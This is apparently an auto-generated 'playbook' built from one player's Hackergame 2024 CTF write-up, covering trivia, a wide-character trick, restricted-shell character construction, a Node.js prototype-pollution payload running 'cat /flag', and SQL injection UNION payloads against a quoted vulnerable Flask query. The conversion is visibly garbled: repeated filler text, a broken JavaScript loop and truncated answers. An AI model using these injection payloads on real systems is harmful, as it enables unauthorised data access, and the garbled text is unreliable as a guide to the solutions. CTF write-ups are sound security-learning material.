# weifeng2356

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-63FB410B8DC94444`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/weifeng2356/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/weifeng2356/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

当前分数：2950，总排名：160 / 2460 AI：0 ， binary：0 ， general：1000 ， math：850 ， web：1100 ❌：表示此题未解出

## Concept

当前分数：2950，总排名：160 / 2460 AI：0 ， binary：0 ， general：1000 ， math：850 ， web：1100 ❌：表示此题未解出

## Objective

Reproduce the documented solution for weifeng2356 and recover the flag.

## Prerequisites

- 1. you must come from USTC; 2. you must be interested in security!

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 喜欢做签到的 CTFer 你们好呀
- 喜欢做签到的 CTFer 你们好呀 (command 2)
- 喜欢做签到的 CTFer 你们好呀 (command 3)
- 猫咪问答（Hackergame 十周年纪念版）

## Tools

python, file

## Phases

### analysis: 喜欢做签到的 CTFer 你们好呀

在比赛首页 - 承办单位处找到 中国科学技术大学 NEBULA 战队（USTC NEBULA） 获得第二个 flag help 查看有哪些 command 可用 一个个试到 env 获得第一个 flag

```bash
ls -la
cat .flag
```

### analysis: 喜欢做签到的 CTFer 你们好呀 (command 2)

在比赛首页 - 承办单位处找到 中国科学技术大学 NEBULA 战队（USTC NEBULA） 获得第二个 flag help 查看有哪些 command 可用 一个个试到 env 获得第一个 flag

```bash
Welcome! Here are all the available commands:

=========== Available Commands ===============

about awards banner bing cat cd echo
email env github help ls members nvim
readme repo sudo sumfetch vi whoami

==============================================
```

### analysis: 喜欢做签到的 CTFer 你们好呀 (command 3)

在比赛首页 - 承办单位处找到 中国科学技术大学 NEBULA 战队（USTC NEBULA） 获得第二个 flag help 查看有哪些 command 可用 一个个试到 env 获得第一个 flag

```bash
PWD=<REDACTED_SECRET>
ARCH=loong-arch
NAME=Nebula-Dedicated-High-Performance-Workstation
OS=NixOS❄️
FLAG=<REDACTED_FLAG>
REQUIREMENTS=1. you must come from USTC; 2. you must be interested in security!
```

### analysis: 猫咪问答（Hackergame 十周年纪念版）

1. 在 Hackergame 2015 比赛开始前一天晚上开展的赛前讲座是在哪个教室举行的？（30 分） 搜索 2015 中国科学技术大学第二届信息安全大赛时间，得到 https://lug.ustc.edu.cn/wiki/sec/contest.html?do=export_raw 10 月 17 日 周六晚上 19:30 3A204 网络攻防技巧讲座 2. 众所周知，Hackergame 共约 25 道题目。近五年（不含今年）举办的 Hackergame 中，题目数量最接近这个数字的那一届比赛里有多少人注册参加？（30 分） 3. Hackergame 2018 让哪个热门检索词成为了科大图书馆当月热搜第一？（20 分） 参考当年猫咪问答 第四题 在中国科大图书馆中，有一本书叫做《程序员的自我修养:链接、装载与库》，请问它的索书号是？ 打开中国科大图书馆主页，直接搜索“程序员的自我修养”即可。 4. 在今年的 USENIX Security 学术会议上中国科学技术大学发表了一篇关于电子邮件伪造攻击的论文，在论文中作者提出了 6 种攻击方法，并在多少个电子邮件服务提供商及客户端的

**Expected:** 3A204
...
2682
...
程序员的自我修养
...
336
...
6e90b6
...
1833

### analysis: 比大小王

控制台运行如下代码： 交的不对会提示 检测到异常提交 交得太快会提示 检测到时空穿越，挑战失败！

```javascript
for (let i = 0; i ';
    state.inputs.push(input)
}
state.inputs
submit(state.inputs)
```

### analysis: 旅行照片 4.0

1. 照片拍摄的位置距离中科大的哪个校门更近？（格式：X校区Y门，均为一个汉字） 2. 话说 Leo 酱上次出现在桁架上是……科大今年的 ACG 音乐会？活动日期我没记错的话是？（格式：YYYYMMDD） 地图搜索 科大硅谷 科里科气科创驿站，并通过街景比对 https://map.baidu.com/poi/%E4%B8%AD%E5%9B%BD%E8%9C%80%E5%B1%B1%E7%A7%91%E9%87%8C%E7%A7%91%E6%B0%94%E7%A7%91%E5%88%9B%E9%A9%BF%E7%AB%99(%E7%A7%91%E5%A4%A7%E7%AB%99)/@13054831,3720055,21z,87t,55.23h#panoid=0901050012220925094354214AI&panotype=street&heading=304.77&pitch=5.8&l=21&tn=B_NORMAL_MAP&sc=0&newmap=1&shareurl=1&pid=0901050012220925094354214AI&psp=%7B%22PanoModul

**Expected:** 东校区西门
20240519
...
中央公园
坛子岭
...
积水潭医院
CRH6F-A

### analysis: 不宽的宽字符

假设有一个 wchar_t 类型的字符 '0x1234' 由于是小端序（little-endian），则 0x1234 在内存中的表示是 0x34 0x12 强制转换成 char 类型，变为两个字符 '0x34' '0x12' 将 Z:\theflag 按照如上方法反向转换： 注意到字符串最后被附加了一段 you_cant_get_the_flag 因此还需要一个 '0x00' 让字符串提前结束 随便找一个低八位为 0x00 的字即可 payload

Documented artifact:
Z:\theflag
0x5A 0x3A 0x5C 0x74 0x68 0x65 0x66 0x6C 0x61 0x67

0x3A5A 0x745C 0x6568 0x6C66 0x6761
㩚瑜敨汦条

**Expected:** 㩚瑜敨汦条怀

### exploitation: ❌PowerfulShell

可以使用的字符： 构造出了以下字符

Documented artifact:
~`${}[]\|:123456789+-_=

### exploitation: ❌PowerfulShell (command 2)

可以使用的字符： 构造出了以下字符

```bash
>$$
7
>$-
hB
>$_
input

${-::1} h
${-:1:1} B
${_::1} i
${_:1:1} n
${_:2:1} p
${_:3:1} u
${_:4:1} t
```

### analysis: Node.js is Web Scale

查看源码发现需要往 cmds 里加一个 payload: 'cat /flag' 但现在只能往 store 里加东西，怎么才能同时加到 cmds 里呢？ 诶，proto

**Expected:** POST /set
{"key":"__proto__.payload","value":"cat /flag"}

GET /execute?cmd=payload

### analysis: 窥视未知

查看源码发现可以SQL注入 构造payload 可获得 flag

```python
@app.route("/view")
def view():
    conversation_id = request.args.get("conversation_id")
    results = execute_query(f"select title, contents from messages where id = '{conversation_id}'")
    return render_template("view.html", message=Message(None, results[0], results[1]))
```

**Expected:** ' UNION SELECT id, contents FROM messages WHERE contents LIKE '%flag%' LIMIT 1 --
...
' UNION SELECT id, contents FROM messages WHERE contents LIKE '%flag%' LIMIT 1,1 --

### analysis: 窥视未知 (command 2)

查看源码发现可以SQL注入 构造payload 可获得 flag

Documented artifact:
' OR shown = false AND '1'='1

**Expected:** ' UNION SELECT id, contents FROM messages WHERE contents LIKE '%flag%' LIMIT 1 --
...
' UNION SELECT id, contents FROM messages WHERE contents LIKE '%flag%' LIMIT 1,1 --

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/weifeng2356/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/weifeng2356/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
